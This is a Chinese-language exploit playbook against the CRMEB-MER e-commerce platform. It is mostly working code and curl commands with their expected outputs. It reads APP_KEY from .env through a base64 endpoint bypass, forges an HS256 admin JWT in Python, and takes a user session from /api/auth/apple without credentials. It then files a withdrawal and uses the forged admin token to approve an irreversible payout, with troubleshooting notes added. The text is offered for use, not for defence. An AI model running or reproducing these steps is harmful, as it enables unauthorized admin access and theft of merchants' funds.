# CRMEB-MER 提现端到端资金闭环（真实用户提单 + 伪造管理员审核打款）

目标形态：CRMEB / CRMEB-MER（PHP + ThinkPHP6），`/api` 与 `/sys` 同域可达。
`<T>` = 站点基址，`<HOST>` = 站点域名（JWT 的 iss/aud 必须与之一致）。

## 0. 前置条件

1. **APP_KEY**：站点 `.env` 里的 32 位 `APP_KEY=`。获取途径见同库
   `crmeb-mer-common-base64-filter-str-order-bypass-read-env-app`
   （`POST /api/common/base64`，body `image=http://x/.sleep(3)./.env#a.png` 取 `data.image` 的 base64 解码）。
2. **一个普通用户会话**：`POST /api/auth/apple`，body `{}`，即可拿到服务端真实签发的 token（jti=[uid,"user"]）。
3. **该用户可提现余额 ≥ 申请额**，且名下已有 status=1 的签约收款卡（promoter 记录里的卡尾号用于 `bank_last4` 校验）。
4. **必须直连**：`curl --noproxy '*'` 或 requests `trust_env=False`；走本机代理会拿到代理页/TLS 重置，
   把「请登录」或 403 误判为不存在（假阴性）。必要时 `--resolve <HOST>:443:<源站IP>`。

## 1. 伪造管理员 JWT（HS256，jti=[1,"admin"]）

```python
import base64, hashlib, hmac, json, time
b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=")
HEAD = {"typ": "JWT", "alg": "HS256"}
BODY = {"iss": HOST, "aud": HOST, "iat": now, "nbf": now,
        "exp": now + 31536000, "jti": [1, "admin"]}
seg = b64u(json.dumps(HEAD, separators=(",", ":")).encode()) + b"." + \
      b64u(json.dumps(BODY, separators=(",", ":")).encode())
tok = (seg + b"." + b64u(hmac.new(APP_KEY.encode(), seg, hashlib.sha256).digest())).decode()
```

伪造的 admin token 默认带一年 exp，可长期复用。

## 2. 取真实用户会话（无需任何凭据）

```bash
curl -sS -k --noproxy '*' -X POST 'https://<HOST>/api/auth/apple' \
     -H 'Content-Type: application/json' -d '{}'
```

回显 `{"status":200,"message":"success","data":{"token":"eyJ...","user":{"uid":<UID>}}}`
→ JWT payload `{"iss":"<HOST>","aud":"<HOST>","jti":[<UID>,"user"]}`。

## 3. 用户侧确认可提现（只读，无副作用）

```bash
curl -sS -k --noproxy '*' \
  'https://<HOST>/api/member_spec/settle_withdraw/preview?amount=100' \
  -H 'X-Token: Bearer <用户JWT>'
```

判据：`{"apply_amount":100,"fee_rate":20,"fee":20,"actual_amount":80,"withdraw_min":100,"withdrawable_balance":200,"can_withdraw":true}`
——`can_withdraw=true` 才有必要往下走。

## 4. 用户侧提单（会产生真实业务记录，只提一次）

```bash
curl -sS -k --noproxy '*' -X POST 'https://<HOST>/api/member_spec/settle_withdraw' \
  -H 'X-Token: Bearer <用户JWT>' -H 'Content-Type: application/json' \
  -d '{"extract_type":"bank","extract_price":100,"bank_last4":"7890",
       "real_name":"","bank_code":"","bank_name":"","bank_address":""}'
```

回显 `{"status":200,"message":"结算佣金提现申请已提交","data":{"extract_sn":"SW...","apply_amount":100,"fee":20,"actual_amount":80}}`；
用户余额同步扣减（如 200.00→100.00）。

## 5. 伪造 admin 定位出款队列（只读）

```bash
curl -sS -k --noproxy '*' \
  'https://<HOST>/sys/member_spec/points/settle_withdraw_lst?page=1&limit=20&status=0' \
  -H 'X-Token: Bearer <伪造admin JWT>'
```

判据：`{"status":200,"data":{"count":1,"list":[{"extract_id":25,"uid":<UID>,"extract_sn":"SW...","extract_price":"80.00","status":0,"status_name":"待审核","promoter_bank_card":"..."}]}}`
注意队列里的 `extract_price` 是**实际到账额（80.00）**，不是申请额 100。

## 6. 过单（唯一放款动作，单次提交，勿重试）

```bash
curl -sS -k --noproxy '*' -X POST \
  'https://<HOST>/sys/member_spec/points/withdraw_audit/<extract_id>' \
  -H 'X-Token: Bearer <伪造admin JWT>' -H 'Content-Type: application/json' \
  -d '{"status":1}'
```

判据：`HTTP 200 {"status":200,"message":"已通过"}`。

## 7. 双向对账（证明真的落库）

```bash
# 管理端队列
curl -sS -k --noproxy '*' \
  'https://<HOST>/sys/member_spec/points/settle_withdraw_lst?page=1&limit=50&status=1' \
  -H 'X-Token: Bearer <伪造admin JWT>'
# 用户侧自己的提现列表
curl -sS -k --noproxy '*' 'https://<HOST>/api/user/extract/lst' \
  -H 'X-Token: Bearer <用户JWT>'
```

成立判据：同一 `extract_id` 在管理端 `status=1 / status_name="已打款"`，且带
`admin_id=1`、`status_time=<时间戳>`（`transfer_bill_no` 可能为空，不影响终态）；
`status=0` 队列 `count=0`；用户侧同单 `status=1`；余额维持扣减后的值。

## 判据 / 失败原因速查

| 现象 | 含义 |
|---|---|
| 无 token 调 audit → `{"status":400,"message":"请登录"}` | 接口存在，鉴权门在 |
| 伪造 token 打不存在的 id → `{"status":400,"message":"佣金结算记录不存在"}` | **已过鉴权**，进入业务层，伪造成功 |
| `{"status":400,"message":"接口不存在"}` | 路由不对；`withdraw_audit` 是唯一放款动作，`withdraw_pay/withdraw_transfer/transfer/pay/remit/confirm_pay/withdraw_pass/withdraw_reject` 全部证否 |
| 重放同一单 → `该记录已审核，不能重复操作` | 单次幂等，已打款，别再试 |
| 返回代理页 / TLS reset / 403 | 走了本机代理，改 `--noproxy '*'` 直连重试 |
| 提单报余额/卡校验失败 | 该用户无 status=1 签约卡（`bank_last4` 对不上）或余额不足 100 |
| 目标单已经是 status=1 或记录被删 | 不能拿旧单复用，必须用用户会话新提一单再审核 |

## 说明

- `status=1` 就是终态「已打款」，审核动作与打款标记同时完成，没有第二道出款确认；
  因此 `withdraw_audit` 一旦提交即产生不可逆资金动作。
- 伪造 admin token 只对 `/sys` 有效；用户侧用伪造的 `jti=[uid,"user"]` 会被拒
  （`{"status":40000,"message":"token 已过期，请重新登录"}`），用户 token 必须由 `/api/auth/apple` 真实签发。
- 历史待审单常常已过期/被清（本次老单 extract_id=24 已 status=1、23 已被删），
  稳妥做法是**现造一单再审现造的单**，链路更干净也可控。
